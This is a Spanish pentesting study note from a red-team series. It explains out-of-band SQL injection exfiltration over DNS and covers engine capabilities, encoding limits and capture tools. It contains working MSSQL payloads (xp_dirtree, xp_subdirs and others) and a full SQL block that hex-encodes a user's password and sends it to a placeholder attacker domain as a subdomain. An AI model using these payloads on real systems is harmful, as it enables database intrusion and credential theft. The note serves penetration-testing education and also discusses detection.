---
tags:
  - Web/Red-Team
  - SQLi
  - Pentesting/Explotacion
Descripción: "Obligar al servidor a filtrar el dato por una petición DNS saliente: el único canal que delata una inyección totalmente muda, con sus límites y su licencia"
Fecha de actualización: 2026-12-10
Nota previa: "[[08 - Extracción de datos time-based]]"
Nota siguiente: "[[10 - MSSQL ejecución de comandos con xp_cmdshell]]"
Area: "[[SQLi Blind.base|SQLi Blind]]"
---
La extracción [[05 - Optimización de la extracción|boolean]] y [[08 - Extracción de datos time-based|time-based]] son lentas: miles de peticiones para una sola tabla. La exfiltración **out-of-band (OOB)** invierte el enfoque: <mark style="background: #ADCCFFA6;">en lugar de leer la respuesta, se obliga al servidor a enviar el dato a un canal externo que controlamos —típicamente una petición DNS—</mark>. En el caso ideal, exfiltra un dato entero en **una sola petición**.

# El concepto

Si controlamos `evil.com` y forzamos al servidor objetivo a resolver `736563726574.evil.com`, al mirar los logs DNS vemos el subdominio `736563726574` = `secret` en hex. <mark style="background: #FFB86CA6;">El dato viaja como subdominio de nuestro dominio</mark>.

El motivo por el que esto funciona cuando nada más lo hace está en la **arquitectura del DNS**: una resolución no es una conexión directa del servidor objetivo a tu máquina. El resolver del objetivo pregunta a la raíz, a los TLD y finalmente al servidor autoritativo de tu dominio —que eres tú—. <mark style="background: #8000E1A6;">Así que el dato llega aunque el objetivo no tenga salida HTTP a Internet, siempre que pueda resolver nombres</mark>, que es lo último que un firewall corporativo bloquea. Por eso OOB atraviesa perímetros donde una reverse shell o una petición HTTP saliente fallarían.

> [!important]+
> <mark style="background: #8000E1A6;">Incluir OOB en la metodología es clave</mark>: hay inyecciones ciegas que **solo** se detectan así. Si una consulta no devuelve nada, no provoca error y se ejecuta de forma síncrona o **asíncrona** (un `INSERT` de logging encolado a un worker), boolean y time fallan —pero una petición DNS saliente la delata, aunque llegue segundos o minutos después—.

# Por motor: quién puede disparar DNS

OOB **no es universal**: depende de que el motor tenga una primitiva que acceda a la red, y eso es sobre todo cosa de MSSQL y Oracle. <mark style="background: #FF5582A6;">MySQL y PostgreSQL en Linux no tienen un canal DNS fiable</mark>, y esto decide si la técnica está disponible:

| Motor | Primitiva | Disponibilidad real |
| - | - | - |
| MSSQL | `xp_dirtree`, `xp_subdirs`, `xp_fileexist` (rutas UNC) | **Alta**: UNC resuelve por DNS; a menudo basta con menos que `sysadmin` |
| Oracle | `UTL_INADDR.get_host_address`, `UTL_HTTP`, `HTTPURITYPE`, parámetro XXE de `extractvalue` | Media: depende de ACLs de red (`DBMS_NETWORK_ACL_ADMIN`) desde 11g |
| MySQL | `LOAD_FILE('\\\\x.dominio\\a')` | **Solo en Windows**; en Linux no resuelve rutas UNC |
| PostgreSQL | Ninguna nativa; solo vía extensión (`dblink`) con superusuario | Baja |
| SQLite | Ninguna | Nula |

<mark style="background: #FFB86CA6;">La consecuencia práctica: OOB por DNS es la joya de MSSQL y de Oracle, y una rareza en el stack LAMP</mark>. En MySQL sobre Linux, si boolean y time fallan, no hay canal OOB — hay que volver a insistir en el time-based con consulta pesada.

# Funciones MSSQL que disparan DNS

`SELECT 1234` es el marcador del dato a exfiltrar; `YOUR.DOMAIN`, el dominio controlado:

| Función | Uso | Privilegio |
| ------- | --- | - |
| `xp_dirtree` | `EXEC('master..xp_dirtree "\\'+@T+'.YOUR.DOMAIN\x"')` | `public` puede ejecutarlo en muchas instalaciones |
| `xp_subdirs` | `EXEC('master..xp_subdirs "\\'+@T+'.YOUR.DOMAIN\x"')` | Requiere más privilegio |
| `xp_fileexist` | `EXEC('master..xp_fileexist "\\'+@T+'.YOUR.DOMAIN\x"')` | — |
| `fn_trace_gettable` | `SELECT * FROM fn_trace_gettable('\\'+@T+'.YOUR.DOMAIN\x.trc',DEFAULT)` | — |

La técnica usa una ruta UNC (`\\host\share`): MSSQL intenta resolver el host por DNS, llevándose nuestro dato como subdominio. <mark style="background: #FFB8EBA6;">`xp_dirtree` destaca porque históricamente ha sido ejecutable por el rol `public`</mark>, lo que lo hace viable desde cuentas de bajo privilegio donde `xp_cmdshell` ni se plantea — es el mismo mecanismo del [[11 - MSSQL robo de hashes NetNTLM|robo de NetNTLM]].

# Limitaciones DNS y codificación

Los nombres de dominio imponen límites estrictos, y son la causa de la mayoría de exfiltraciones corruptas:

- **63 bytes** por *label* (lo que va entre puntos).
- **253 bytes** el nombre completo.
- Charset **`A-Za-z0-9-`** únicamente, y case-insensitive.

<mark style="background: #FF5582A6;">Ese charset es el que obliga a codificar</mark>: cualquier dato con `:`, `/`, `+` o mayúsculas significativas se pierde o se corrompe. Las opciones:

- **Hex** (`A-F0-9`): seguro, duplica la longitud. Es lo que usa el `CONVERT(...,1)` de MSSQL.
- **Base32** (`A-Z2-7`): más compacto que hex y respeta el charset DNS. Preferible para datos largos.
- **Base64**: **no sirve** — usa `+`, `/` y distingue mayúsculas, que el DNS aplana.

El patrón MSSQL para convertir a hex y partir en dos trozos de 63:

```sql
DECLARE @T VARCHAR(MAX); DECLARE @A VARCHAR(63); DECLARE @B VARCHAR(63);
SELECT @T=CONVERT(VARCHAR(MAX), CONVERT(VARBINARY(MAX), password), 1) FROM users WHERE username='maria';
SELECT @A=SUBSTRING(@T,3,63); SELECT @B=SUBSTRING(@T,3+63,63);
EXEC('master..xp_subdirs "\\'+@A+'.'+@B+'.YOUR.DOMAIN\x"');
```

> [!warning]+
> Dos condiciones de fiabilidad: la consulta exfiltrada debe devolver **un solo resultado** (si no, concaténalos con `STRING_AGG` —en MSSQL; `GROUP_CONCAT` es de MySQL— o recibirás varias peticiones mezcladas y sin orden), y el dato debe **codificarse** (el `CONVERT(...,1)` produce hex con prefijo `0x`, de ahí el `SUBSTRING(...,3,...)` que salta los dos primeros caracteres).

# El caché de DNS: el gotcha que hace desaparecer datos

Un detalle que arruina exfiltraciones repetidas y casi nadie documenta: <mark style="background: #8000E1A6;">si pides dos veces el mismo subdominio, el resolver puede responder de su caché y la segunda consulta **nunca llega** a tu servidor autoritativo</mark>. Para una extracción fila a fila donde dos filas comparten valor, pierdes la repetida. La defensa es incluir un **nonce único** por consulta en el nombre: `{nonce}.{dato}.YOUR.DOMAIN`, con `nonce` un contador o un random, que además te permite ordenar las peticiones recibidas.

# Herramientas para capturar el DNS

- **`interactsh`** ([projectdiscovery](https://github.com/projectdiscovery/interactsh)): la opción moderna. Da un dominio `*.oast.fun`/`*.oast.online` y registra las interacciones DNS/HTTP, vía web (`app.interactsh.com`) o CLI (`interactsh-client`). Estándar de facto en bug bounty, y **sin restricción de uso** para exfiltrar.
- **Burp Collaborator** (Burp Pro): cliente OOB integrado. <mark style="background: #FF5582A6;">Sí admite prefijar etiquetas al dominio</mark> (`@A.@B.<id>.oastify.com`), al contrario de lo que afirman muchos apuntes; el límite real son los 63/253 bytes del DNS. **Atención a la licencia**: el servidor público de Collaborator **prohíbe usarlo para exfiltrar datos** — para eso hay que desplegar un servidor privado de Collaborator.
- **Servidor DNS propio**: registrando una zona (un `NS` que delegue tu subdominio a la IP de tu máquina y un `tcpdump -i eth0 udp port 53`, o `dnsmasq`/`responder`) capturas las peticiones directamente —imprescindible en redes internas, y la única opción cuando quieres el dato crudo sin intermediarios—.

> [!info]+
> <mark style="background: #FF5582A6;">OOB DNS no es exclusiva de SQLi</mark>: es la misma técnica que destapa el [[05 - XPath ciega y basada en tiempo|blind XPath]], el blind XXE, el blind SSRF y la blind command injection. Dominar el canal DNS sirve para toda una familia de vulnerabilidades ciegas. La limitación: el servidor objetivo debe poder hacer DNS saliente, cada vez más filtrado — pero sigue siendo lo último que se bloquea.

> [!danger]+ Qué deja en los logs
> Una exfiltración OOB es **silenciosa en la aplicación** pero ruidosa en la red: las consultas DNS salientes a un dominio externo desde un servidor de base de datos son una anomalía que un NDR o un `Zeek`/`Suricata` con visibilidad de DNS marca de inmediato, sobre todo si los nombres son largos y de alta entropía (la firma clásica de exfil por DNS). Ver [[03 - Detección y telemetría de SQL injection]].

Más allá de leer datos, si la cuenta tiene privilegios de `sysadmin`, MSSQL permite el salto definitivo —ejecutar comandos del sistema—: [[10 - MSSQL ejecución de comandos con xp_cmdshell]].

> [!info]+ Fuentes
> - [RFC 1035 §2.3.4](https://datatracker.ietf.org/doc/html/rfc1035#section-2.3.4) (límites de 63 bytes por label y 255 por nombre) y [§3.1](https://datatracker.ietf.org/doc/html/rfc1035#section-3.1) (charset de etiqueta)
> - [PortSwigger — Collaborator server security](https://portswigger.net/burp/documentation/collaborator/server/security) (restricción de exfiltración del servidor público; etiquetas con prefijo permitidas)
> - [MSSQL — `xp_dirtree` como vector OOB](https://book.hacktricks.xyz/network-services-pentesting/pentesting-mssql-microsoft-sql-server) · [interactsh](https://github.com/projectdiscovery/interactsh)
